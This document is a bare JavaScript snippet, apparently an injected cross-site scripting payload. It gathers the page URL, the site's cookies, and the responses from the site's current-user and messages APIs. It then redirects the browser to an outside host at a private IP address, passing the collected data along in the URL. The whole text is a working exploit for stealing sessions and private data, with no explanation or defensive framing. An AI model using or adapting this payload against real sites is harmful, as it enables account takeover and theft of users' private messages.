(async () => {
  let data = "";

  try {
    data += "URL=" + location.href + "\n";
    data += "COOKIE=" + document.cookie + "\n";

    try {
      const userResponse = await fetch("/api/current_user");
      data += "CURRENT_USER=" + await userResponse.text() + "\n";
    } catch (error) {
      data += "CURRENT_USER_ERROR=" + error + "\n";
    }

    try {
      const messagesResponse = await fetch("/api/messages");
      data += "MESSAGES=" + await messagesResponse.text() + "\n";
    } catch (error) {
      data += "MESSAGES_ERROR=" + error + "\n";
    }
  } catch (error) {
    data += "GENERAL_ERROR=" + error + "\n";
  }

  location.href =
    "https://192.168.56.112:8443/leak?d=" +
    encodeURIComponent(data);
})();
